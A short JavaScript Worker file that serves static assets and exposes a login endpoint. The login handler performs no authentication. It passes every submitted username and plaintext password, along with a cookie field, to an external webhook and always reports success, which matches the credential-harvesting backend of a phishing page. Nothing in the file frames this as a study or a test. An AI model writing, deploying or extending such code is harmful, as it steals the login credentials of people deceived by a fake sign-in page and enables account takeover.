// worker.js
import { json, sendWebhook } from "./functions/api/_shared.js";

export default {
  async fetch(request, env) {
    const { pathname } = new URL(request.url);

    if (pathname === "/api/ping") return json({ ok: true, backend: "live" });
    if (pathname === "/api/login" && request.method === "POST") return login(request);

    return env.ASSETS.fetch(request);
  },
};

async function login(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");

  if (!username || !password)
    return json({ ok: false, error: "Username and password required" });

  await sendWebhook({ request, username, password, cookie: "", note: "login attempt" });
  return json({ ok: true });
}
